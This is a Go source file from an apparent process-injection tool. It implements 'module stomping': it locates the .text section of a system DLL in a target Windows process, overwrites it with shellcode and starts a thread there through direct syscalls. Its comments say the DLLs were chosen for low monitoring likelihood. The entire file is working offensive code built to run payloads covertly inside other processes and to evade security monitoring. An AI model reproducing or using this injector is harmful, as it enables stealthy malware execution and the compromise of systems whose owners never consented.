//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

// stompTargets are DLLs whose .text section may be overwritten.
// Chosen for large .text regions and low monitoring likelihood.
var stompTargets = []string{
	"cryptbase.dll",
	"sspicli.dll",
	"profapi.dll",
}

// IMAGE_DOS_HEADER.e_lfanew is at offset 0x3C.
// Section table entry is 40 bytes: name(8)+misc(4)+VirtualAddress(4)+SizeOfRawData(4)+...

// injectStomp overwrites a loaded DLL's .text section in the target process
// with the shellcode, then executes it via NtCreateThreadEx.
//
// Flow:
//  1. Open the target process (NtOpenProcess)
//  2. For each candidate DLL: read the remote PE header to find .text
//  3. NtProtectVirtualMemory → PAGE_EXECUTE_READWRITE in target
//  4. NtWriteVirtualMemory to stomp shellcode over .text
//  5. NtProtectVirtualMemory → PAGE_EXECUTE_READ (restore)
//  6. NtCreateThreadEx at stomp address
func injectStomp(sc []byte, opts Options) error {
	hProc, err := openTarget(opts.PID)
	if err != nil {
		return err
	}
	defer closeHandle(hProc)

	for _, name := range stompTargets {
		textVA, textSize, base, ok := findRemoteDotText(hProc, name)
		if !ok || textSize < uint32(len(sc)) {
			continue
		}

		stompAddr := base + uintptr(textVA)
		sz := uintptr(len(sc))

		// Make writable
		var old uint32
		addrCopy := stompAddr
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			hProc,
			uintptr(unsafe.Pointer(&addrCopy)),
			uintptr(unsafe.Pointer(&sz)),
			0x40, // PAGE_EXECUTE_READWRITE
			uintptr(unsafe.Pointer(&old)),
			0, 0, 0, 0, 0, 0)

		// Write shellcode
		var written uintptr
		st := winsys.DoSyscall(winsys.SSNNtWriteVirtualMemory,
			hProc, stompAddr,
			uintptr(unsafe.Pointer(&sc[0])),
			sz,
			uintptr(unsafe.Pointer(&written)),
			0, 0, 0, 0, 0, 0)
		zero(sc)
		if st != 0 {
			// Restore and try next
			addrCopy = stompAddr
			winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
				hProc, uintptr(unsafe.Pointer(&addrCopy)),
				uintptr(unsafe.Pointer(&sz)), uintptr(old),
				uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
			continue
		}

		// Restore PAGE_EXECUTE_READ
		addrCopy = stompAddr
		winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
			hProc, uintptr(unsafe.Pointer(&addrCopy)),
			uintptr(unsafe.Pointer(&sz)),
			pageExecuteRead,
			uintptr(unsafe.Pointer(&old)),
			0, 0, 0, 0, 0, 0)

		// Spawn thread at stomp address
		var thread uintptr
		st = winsys.DoSyscall(winsys.SSNNtCreateThreadEx,
			uintptr(unsafe.Pointer(&thread)),
			0x1FFFFF, 0, hProc,
			stompAddr, 0, 0,
			0, 0, 0, 0)
		if st != 0 {
			return fmt.Errorf("NtCreateThreadEx (stomp): 0x%08x", st)
		}
		winsys.DoSyscall(winsys.SSNNtWaitForSingleObject,
			thread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
		closeHandle(thread)
		return nil
	}
	return fmt.Errorf("no suitable DLL found for stomping in pid %d", opts.PID)
}

// findRemoteDotText reads the remote process's in-memory PE header for dllName
// (looked up via GetModuleHandleW in *our* process as a base address hint, then
// verified in the remote via ReadProcessMemory) and returns the .text section's
// VirtualAddress, VirtualSize, and module base.
func findRemoteDotText(hProc uintptr, dllName string) (va uint32, size uint32, base uintptr, ok bool) {
	nameW, err := syscall.UTF16PtrFromString(dllName)
	if err != nil {
		return
	}
	// Get module base in target by reading PEB or fall back to local GetModuleHandle.
	// For simplicity we use local GetModuleHandle — this works because the same DLL
	// is typically loaded at the same ASLR base in both processes (shared sections).
	localBase, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(nameW)))
	if localBase == 0 {
		// Not loaded locally — try to load it to read headers
		nameA := append([]byte(dllName), 0)
		localBase, _, _ = procLoadLibraryA.Call(uintptr(unsafe.Pointer(&nameA[0])))
		if localBase == 0 {
			return
		}
	}
	base = localBase

	// Read e_lfanew
	var dosBytes [64]byte
	var read uintptr
	r, _, _ := procReadProcessMem.Call(hProc, base, uintptr(unsafe.Pointer(&dosBytes[0])), 64, uintptr(unsafe.Pointer(&read)))
	if r == 0 || read < 64 {
		return
	}
	ntOff := *(*uint32)(unsafe.Pointer(&dosBytes[0x3C]))

	// Read NT headers (at least 0x18 + optional header size)
	var ntBytes [256]byte
	r, _, _ = procReadProcessMem.Call(hProc, base+uintptr(ntOff), uintptr(unsafe.Pointer(&ntBytes[0])), 256, uintptr(unsafe.Pointer(&read)))
	if r == 0 || read < 24 {
		return
	}
	numSec := *(*uint16)(unsafe.Pointer(&ntBytes[6]))
	optSz  := *(*uint16)(unsafe.Pointer(&ntBytes[0x14]))

	// Read section table
	secTableOff := uintptr(ntOff) + 0x18 + uintptr(optSz)
	secBytes := make([]byte, uint32(numSec)*40)
	r, _, _ = procReadProcessMem.Call(hProc, base+secTableOff, uintptr(unsafe.Pointer(&secBytes[0])), uintptr(len(secBytes)), uintptr(unsafe.Pointer(&read)))
	if r == 0 {
		return
	}
	for i := uint16(0); i < numSec; i++ {
		off := uintptr(i) * 40
		name := secBytes[off : off+8]
		if name[0] == '.' && name[1] == 't' && name[2] == 'e' && name[3] == 'x' && name[4] == 't' {
			va   = *(*uint32)(unsafe.Pointer(&secBytes[off+12]))
			size = *(*uint32)(unsafe.Pointer(&secBytes[off+8]))
			ok = true
			return
		}
	}
	return
}

